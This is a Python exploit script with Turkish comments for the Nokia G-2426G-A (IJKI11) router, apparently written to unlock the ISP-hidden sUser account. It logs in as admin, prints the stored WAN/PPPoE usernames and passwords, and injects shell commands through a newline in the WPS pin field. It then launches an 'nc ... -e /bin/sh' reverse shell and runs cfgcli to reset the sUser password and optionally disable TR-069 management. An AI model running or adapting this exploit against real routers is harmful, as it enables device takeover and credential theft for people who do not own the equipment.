#!/usr/bin/env python3
# SPDX-License-Identifier: MIT
# Copyright (c) 2026 [Adın veya GitHub Kullanıcı Adın]
#
# Permission is hereby granted, free of charge, to any person obtaining a copy
# of this software and associated documentation files (the "Software"), to deal
# in the Software without restriction, including without limitation the rights
# to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
# copies of the Software, and to permit persons to whom the Software is
# furnished to do so, subject to the following conditions:
#
# The above copyright notice and this permission notice shall be included in all
# copies or substantial portions of the Software.
#
# THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
# IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
# FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
# AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
# LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
# OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
# SOFTWARE.
"""Nokia G-2426G-A (IJKI11) WPS newline zafiyetiyle sUser parolasini ayarlar.

Bagimliliklar: Python 3, requests, cryptography, pycryptodome.
Baska bir dosya veya firmware/rootfs gerekmez.
"""

import argparse
import base64
import json
import os
import re
import shlex
import socket
import sys
import threading
import time
from urllib.parse import urlencode

import requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

SAFE_PASSWORD = re.compile(r"^[A-Za-z0-9!@_:=+,\./-]{10,24}$")


def esc(value):
    return value.replace("+", "-").replace("/", "_").replace("=", ".")


def unesc(value):
    return value.replace("-", "+").replace("_", "/").replace(".", "=")


def encrypt_post(public_key_pem, plaintext):
    key = os.urandom(16)
    iv = os.urandom(16)
    ciphertext = AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plaintext.encode(), 16))
    aes_info = base64.b64encode(key).decode() + " " + base64.b64encode(iv).decode()
    public_key = serialization.load_pem_public_key(public_key_pem.encode())
    encrypted_key = public_key.encrypt(aes_info.encode(), padding.PKCS1v15())
    body = (
        "encrypted=1&ct="
        + esc(base64.b64encode(ciphertext).decode().rstrip("="))
        + "&ck="
        + esc(base64.b64encode(encrypted_key).decode())
    )
    return body, key, iv


class Client:
    def __init__(self, base_url):
        self.base_url = base_url.rstrip("/")
        self.session = requests.Session()
        self.key = None
        self.iv = None
        self.sid = None
        self.token = None
        self.pubkey = None

    def login(self, username, password):
        page = self.session.get(self.base_url + "/", timeout=15).text
        nonce = re.search(r'var nonce\s*=\s*"([^"]*)"', page).group(1)
        csrf = re.search(r'var token\s*=\s*"([^"]*)"', page).group(1)
        public_key = re.search(r"var pubkey = '(.*?)';", page, re.S).group(1)
        public_key = public_key.replace("\\\n", "\n").replace("\\", "")
        plaintext = "&username=%s&password=%s&csrf_token=%s&nonce=%s&enckey=%s&enciv=%s" % (
            username,
            password,
            csrf,
            nonce,
            esc(base64.b64encode(os.urandom(16)).decode()),
            "",
        )
        body, self.key, self.iv = encrypt_post(public_key, plaintext)
        response = self.session.post(
            self.base_url + "/login.cgi",
            data=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            timeout=15,
        )
        if response.status_code != 299:
            raise RuntimeError("Yonetici girisi basarisiz: HTTP %s" % response.status_code)
        self.sid = response.headers.get("X-SID")

    def decrypt(self, text):
        stripped = text.strip()
        if not stripped:
            return stripped
        for convert in (lambda value: value, unesc):
            try:
                raw = base64.b64decode(convert(stripped), validate=True)
                if len(raw) >= 16 and len(raw) % 16 == 0:
                    return unpad(AES.new(self.key, AES.MODE_CBC, self.iv).decrypt(raw), 16).decode(
                        "utf-8", "replace"
                    )
            except Exception:
                pass
        return text

    def init_crypto(self):
        page = self.session.get(self.base_url + "/user_glb.cgi", timeout=20).text
        page = self.decrypt(page)
        token_match = (
            re.search(r'name=["\']csrf_token["\']\s+value=["\']([^"\']+)', page)
            or re.search(r'csrf_token["\']?\s*[:=]\s*["\']([^"\']+)', page)
            or re.search(r"var\s+token\s*=\s*[\"']([^\"']+)", page)
        )
        pubkey_match = re.search(r"var\s+pubkey\s*=\s*'(.*?)';", page, re.S)
        if not token_match or not pubkey_match:
            raise RuntimeError("Sayfa CSRF/AES bilgileri alinamadi.")
        self.token = token_match.group(1)
        self.pubkey = pubkey_match.group(1).replace("\\\n", "\n").replace("\\", "")

    def secure_post(self, path, fields):
        data = dict(fields)
        data.setdefault("csrf_token", self.token)
        body, _, _ = encrypt_post(self.pubkey, urlencode(data))
        return self.session.post(
            self.base_url + path,
            data=body,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            timeout=30,
        )

    def run_payload(self, payload):
        return self.secure_post(
            "/wlan_config.cgi?sta_pin",
            {"wl_id": "1", "pin_number": "1234\n" + payload + "\n", "pin_mode": "sta_pin"},
        )


def show_wan_credentials(base_url, admin_user, admin_password):
    """sUser islemlerinden once app oturumuyla WAN kimliklerini goster."""
    login = requests.post(
        base_url + "/login_app.cgi",
        data={"name": admin_user, "pswd": admin_password, "ver": "1", "srip": "192.168.1.100"},
        timeout=15,
    )
    try:
        login_data = login.json()
    except ValueError:
        login_data = {}
    if login.status_code != 200 or login_data.get("result") != 0:
        raise RuntimeError(f"WAN bilgileri icin app girisi basarisiz: HTTP {login.status_code} {login.text[:200]!r}")

    cookie = login_data["cookie"]
    session = requests.Session()
    session.cookies.set("sid", cookie["sid"].split("=", 1)[1])
    session.cookies.set("lsid", cookie["lsid"].split("=", 1)[1])
    response = session.get(base_url + "/wan_list_app.cgi", timeout=15)
    response.raise_for_status()
    wan_data = response.json()
    print("[+] WAN / PPPoE kimlik bilgileri:")
    shown = 0
    for connection in wan_data.get("wan_list", []):
        username = connection.get("Username")
        password = connection.get("Password")
        if not username and not password:
            continue
        shown += 1
        print(f"    Baglanti: {connection.get('Name', connection.get('oid', '?'))}")
        print(f"      Username: {username or ''}")
        print(f"      Password: {password or ''}")
    if not shown:
        print("    Kayitli WAN kullanici/parola bilgisi bulunamadi.")


def apply_via_reverse_shell(client, router_host, password, disable_cwmp=False, enable_wan_port_mapping=False):
    """Komutlari WPS pin alanina sigdirmak yerine kisa nc payload'i ile gonder."""
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect((router_host, 80))
        callback_ip = probe.getsockname()[0]
    finally:
        probe.close()

    listener = socket.socket()
    listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    listener.bind(("0.0.0.0", 4444))
    listener.listen(1)
    listener.settimeout(40)
    worker_error = []

    def start_shell():
        try:
            client.run_payload(f"nc {callback_ip} 4444 -e /bin/sh")
        except Exception as exc:
            # Baglanti canli kaldigi icin CGI zaman asimi normaldir.
            if "ReadTimeout" not in type(exc).__name__:
                worker_error.append(exc)

    worker = threading.Thread(target=start_shell, daemon=True)
    worker.start()
    try:
        connection, address = listener.accept()
        print(f"[+] Router shell baglantisi kuruldu: {address[0]}")
        connection.settimeout(15)
        quoted_password = shlex.quote(password)
        commands = (
            "cp /sbin/cfgcli /tmp/cfgcli\n"
            "/tmp/cfgcli -s InternetGatewayDevice.X_Authentication.WebAccount.Enable true\n"
            f"/tmp/cfgcli -s InternetGatewayDevice.X_Authentication.WebAccount.Password {quoted_password}\n"
            f"/tmp/cfgcli -s InternetGatewayDevice.X_Authentication.WebAccount.PresetPassword {quoted_password}\n"
        )
        if disable_cwmp:
            commands += (
                "/tmp/cfgcli -s InternetGatewayDevice.ManagementServer.EnableCWMP false\n"
                "/tmp/cfgcli -g InternetGatewayDevice.ManagementServer.EnableCWMP\n"
            )
        if enable_wan_port_mapping:
            commands += (
                "/tmp/cfgcli -s InternetGatewayDevice.X_ASB_COM_PreConfig.X_ASB_COM_WanPortMappingDisable 0\n"
                "/tmp/cfgcli -g InternetGatewayDevice.X_ASB_COM_PreConfig.X_ASB_COM_WanPortMappingDisable\n"
            )
        commands += "rm -f /tmp/cfgcli\nexit\n"
        connection.sendall(commands.encode())
        chunks = []
        while True:
            try:
                chunk = connection.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        connection.close()
        output = b"".join(chunks).decode("utf-8", "replace")
        print(output[-3000:])
        if (f"WebAccount.Password={password} success!" not in output
                or f"WebAccount.PresetPassword={password} success!" not in output):
            raise RuntimeError("cfgcli parola ayarini dogrulayamadi; shell ciktisini kontrol edin.")
        if disable_cwmp and "InternetGatewayDevice.ManagementServer.EnableCWMP=false" not in output:
            raise RuntimeError("CWMP kapatma ayari dogrulanamadi; shell ciktisini kontrol edin.")
        if enable_wan_port_mapping and "InternetGatewayDevice.X_ASB_COM_PreConfig.X_ASB_COM_WanPortMappingDisable=0" not in output:
            raise RuntimeError("WAN port mapping ayari dogrulanamadi; shell ciktisini kontrol edin.")
    finally:
        listener.close()
        worker.join(timeout=5)
    if worker_error:
        raise worker_error[0]


def parse_args():
    parser = argparse.ArgumentParser(
        description="Nokia G-2426G-A (IJKI11) routerda sUser hesabini etkinlestirir/parolasini degistirir."
    )
    parser.add_argument("--host", default="192.168.1.1", help="Router IP adresi")
    parser.add_argument("--admin-user", default="admin", help="Yonetici kullanici adi")
    parser.add_argument("--admin-password", required=True, help="Mevcut yonetici parolasi")
    parser.add_argument("--new-suser-password", default="Strong123!", help="Yeni sUser parolasi")
    parser.add_argument("--disable-cwmp", action="store_true", help="TR-069/CWMP yonetimini kapat")
    parser.add_argument("--enable-wan-port-mapping", action="store_true", help="X_ASB_COM_WanPortMappingDisable degerini 0 yap")
    parser.add_argument("--check", action="store_true", help="Yalnizca sleep 3 testi yap; ayar degistirme")
    return parser.parse_args()


def main():
    args = parse_args()
    if not SAFE_PASSWORD.fullmatch(args.new_suser_password):
        raise SystemExit("Parola 10-24 karakter olmali; harf/rakam ve !@_:=+,./- karakterlerini kullanin.")

    base_url = "http://" + args.host
    client = Client(base_url)
    client.login(args.admin_user, args.admin_password)
    client.init_crypto()
    print("[+] Web oturumu ve sayfa CSRF/AES bilgileri alindi.")
    show_wan_credentials(base_url, args.admin_user, args.admin_password)

    started = time.monotonic()
    response = client.run_payload("sleep 3")
    elapsed = time.monotonic() - started
    body = client.decrypt(response.text).strip()
    print(f"[+] Zafiyet testi: HTTP {response.status_code}, {elapsed:.1f} saniye, yanit={body!r}")
    if elapsed < 2.5:
        raise SystemExit("[-] Beklenen gecikme yok; firmware uyumlu olmayabilir. Degisiklik yapilmadi.")
    if args.check:
        print("[+] Zafiyet dogrulandi. Herhangi bir ayar degistirilmedi.")
        return

    apply_via_reverse_shell(client, args.host, args.new_suser_password, args.disable_cwmp, args.enable_wan_port_mapping)

    # Kimlik servisi gecikirse ikinci denemeden once 65 saniye bekle.
    # Boylece hesap kisa araliklarla yapilan basarisiz denemelerle kilitlenmez.
    last_error = ""
    for attempt, delay in enumerate((10, 65), start=1):
        print(f"[*] Giris dogrulamasi icin {delay} saniye bekleniyor ({attempt}/2)...")
        time.sleep(delay)
        login = requests.post(
            base_url + "/login_app.cgi",
            data={"name": "sUser", "pswd": args.new_suser_password, "ver": "1", "srip": "192.168.1.100"},
            timeout=15,
        )
        if login.status_code == 200 and '"result":0' in login.text:
            print("[+] Dogrulama basarili.")
            print(f"[+] Web: {base_url}/  kullanici=sUser  parola={args.new_suser_password}")
            return
        last_error = f"HTTP {login.status_code} {login.text[:200]!r}"
        if login.status_code == 423:
            break
    raise SystemExit(f"[-] Giris dogrulanamadi: {last_error}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        raise SystemExit("Iptal edildi.")
    except Exception as exc:
        raise SystemExit(f"[-] Hata: {type(exc).__name__}: {exc}")
